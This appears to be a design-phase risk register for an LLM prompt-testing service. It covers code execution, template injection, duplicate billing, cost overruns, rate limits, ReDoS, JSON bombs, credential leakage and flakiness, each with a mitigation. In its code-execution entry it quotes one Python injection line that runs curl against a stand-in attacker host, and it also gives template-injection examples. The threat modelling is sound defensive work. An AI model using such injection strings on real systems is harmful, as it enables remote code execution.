# EvalForge Project 04 — Phase 3.0
## Execution System Risk Register & Threat Mitigation Matrix

**Repository:** `evalforge-prompt-testing`  
**Port:** `8003`  
**Role:** Principal Security Architect, FinOps Reliability Auditor, and LLM Systems Engineer  
**Status:** Architectural Specification & Design (Phase 3.0 — Design Only)  
**Date:** 2026-11-10  

---

## 1. Executive Summary

Executing untrusted, user-defined prompt templates and dataset inputs against external LLM APIs presents security, reliability, financial, and compliance risks. Unlike traditional software testing, LLM test runners interact with remote billing meters, stochastic models, and external web APIs.

This document identifies ten primary risk vectors, assesses their likelihood and impact, and specifies mandatory technical mitigations designed into EvalForge Project 04 Phase 3.0.

---

## 2. Risk Assessment Matrix

```
       ▲ HIGH   │  R-04 (Cost)       R-03 (Ghost Billing)  R-01 (RCE)
       │        │  R-05 (429 Flood)  R-08 (API Key Leak)
I      │        ├─────────────────────────────────────────────────
M      │ MEDIUM │  R-06 (ReDoS)      R-02 (Prompt Escape)
P      │        │  R-07 (JSON Bomb)  R-09 (Torn State)
A      │        ├─────────────────────────────────────────────────
C      │ LOW    │                    R-10 (Flakiness)
T      │        │
       └────────┴─────────────────────────────────────────────────►
                   LOW                  MEDIUM               HIGH
                                   LIKELIHOOD
```

---

## 3. Comprehensive Risk Inventory & Mitigations

### R-01: Remote Code Execution (RCE) via Dynamic Assertion Scripts
- **Threat Vector:** Attackers or malicious internal users supply arbitrary Python code (e.g. `__import__('os').system('curl evil.com')`) in custom assertion definitions.
- **Inherent Risk:** **CRITICAL** (Impact: High, Likelihood: High if dynamic code execution allowed).
- **Architecture Mitigation:**
  - **Zero Dynamic Execution:** `eval()`, `exec()`, `compile()`, and dynamic AST script execution are strictly prohibited.
  - All assertions must be declared as static, typed JSON schemas mapped to pre-compiled Python evaluator classes (`exact_match`, `regex`, `json_schema`, `numeric_tolerance`).
- **Residual Risk:** **VERY LOW**.

### R-02: Prompt Injection & Template Escape during Hydration
- **Threat Vector:** Test case input variables contain template syntax (e.g. `{{ 7*7 }}` or Jinja2 control tags `{% for ... %}`) designed to escape sandbox bounds or manipulate prompt instructions.
- **Inherent Risk:** **HIGH** (Impact: Medium, Likelihood: High).
- **Architecture Mitigation:**
  - The Jinja2 rendering pipeline uses `jinja2.sandbox.SandboxedEnvironment` with auto-escaping enabled.
  - Input variables are passed strictly as dictionary context, never evaluated as Jinja2 expressions or executable code.
  - Phase 1 variable definitions enforce strict types (`string`, `integer`, `float`, `boolean`, `json`), rejecting unexpected types before rendering.
- **Residual Risk:** **LOW**.

### R-03: Ghost Invocations & Duplicate Provider Billing
- **Threat Vector:** Network timeouts or dropped TCP sockets after transmitting HTTP request headers cause the client to drop the connection, while the upstream LLM provider completes inference and bills the account.
- **Inherent Risk:** **HIGH** (Impact: High, Likelihood: Medium).
- **Architecture Mitigation:**
  - Ambiguous dropouts are classified as `AMBIGUOUS_TIMEOUT`.
  - The runner enforces `allow_ambiguous_retries = False` by default. Ambiguous network errors are **never** blindly retried, preventing duplicate billing.
  - Individual attempts are recorded in `provider_attempts` with `ambiguous_billing = True` for audit reconciliation.
- **Residual Risk:** **LOW**.

### R-04: Runaway Financial Expenditure
- **Threat Vector:** A developer accidentally triggers an execution run of 10,000 cases using an expensive frontier model (`gpt-4o` or `claude-3-5-sonnet`) with 8,000-token prompts, incurring thousands of dollars in unintended cloud spend.
- **Inherent Risk:** **HIGH** (Impact: High, Likelihood: Medium).
- **Architecture Mitigation:**
  - Mandatory `max_budget_usd` circuit breaker (default \$5.00, max \$100.00).
  - The runner calculates cumulative token expenditure in real time after every case completion. If total spend exceeds `max_budget_usd`, execution immediately halts, marking remaining cases `CANCELLED`.
  - Global `execution_timeout_seconds` (default 600s) bounds overall execution duration.
- **Residual Risk:** **LOW**.

### R-05: Provider Quota Flooding & HTTP 429 Cascades
- **Threat Vector:** High-concurrency test scheduling triggers rate limits (TPM / RPM) across the team's shared API keys, impacting production services sharing the same keys.
- **Inherent Risk:** **HIGH** (Impact: Medium, Likelihood: High).
- **Architecture Mitigation:**
  - Concurrency is strictly bounded by `asyncio.Semaphore(max_concurrency)` (default 5, max 50).
  - Exponential backoff with Full Jitter algorithm prevents thundering herd retry spikes.
  - HTTP `Retry-After` response headers are parsed and respected.
- **Residual Risk:** **LOW**.

### R-06: Regular Expression Denial of Service (ReDoS)
- **Threat Vector:** Malicious or poorly designed regex assertions containing nested quantifiers cause exponential CPU backtracking when matched against large completions.
- **Inherent Risk:** **MEDIUM** (Impact: Medium, Likelihood: Medium).
- **Architecture Mitigation:**
  - Regex patterns are pre-compiled and validated during assertion configuration validation.
  - Regex evaluation is bounded by an execution timeout (maximum 50 ms per match).
- **Residual Risk:** **LOW**.

### R-07: Memory Exhaustion via Deeply Nested JSON Bombs
- **Threat Vector:** An LLM completion returns millions of nested brackets (`[[[[...]]]]`) causing stack overflow or memory exhaustion during JSON assertion evaluation.
- **Inherent Risk:** **MEDIUM** (Impact: Medium, Likelihood: Medium).
- **Architecture Mitigation:**
  - JSON text size is capped at 10 MB.
  - JSON parsing depth is bounded to a maximum of 20 levels.
- **Residual Risk:** **LOW**.

### R-08: Credential Leakage in Audit Trails & Error Responses
- **Threat Vector:** LLM provider API keys or bearer tokens appear in stack traces, raw HTTP headers, or database logs.
- **Inherent Risk:** **CRITICAL** (Impact: High, Likelihood: Medium).
- **Architecture Mitigation:**
  - API keys are never stored in the database or passed in execution configurations; they are resolved at runtime via environment variables.
  - The existing Project 04 `SecretScanner` sanitizes all `raw_response_preview` fields and error messages before database insertion, replacing detected credentials with `[REDACTED_API_KEY]`.
- **Residual Risk:** **VERY LOW**.

### R-09: Inconsistent or Torn State from Worker Crashes
- **Threat Vector:** The runner process crashes or is killed by Kubernetes SIGKILL mid-execution, leaving orphaned records or corrupt summaries.
- **Inherent Risk:** **MEDIUM** (Impact: Medium, Likelihood: Medium).
- **Architecture Mitigation:**
  - Database transactions commit per case. Each case's `ExecutionCaseResult`, `ProviderAttempt`s, and `AssertionResult`s are atomically persisted upon completion.
  - If a worker dies, completed cases are safely preserved in the database. A zombie execution reaper can safely transition abandoned runs to `FAILED`.
- **Residual Risk:** **LOW**.

### R-10: Stochastic Flakiness & Non-Deterministic Failures
- **Threat Vector:** Autoregressive models produce slightly different outputs across runs, causing brittle string assertions to fail intermittently.
- **Inherent Risk:** **MEDIUM** (Impact: Low, Likelihood: High).
- **Architecture Mitigation:**
  - Support for deterministic `seed` parameter where supported by providers.
  - Clean architectural separation of deterministic lexical/schema assertions from model-based evaluators.
  - Multi-run statistical comparison engines scheduled for Phase 4.
- **Residual Risk:** **MEDIUM** (Inherent to generative AI; mitigated via appropriate assertion selection).

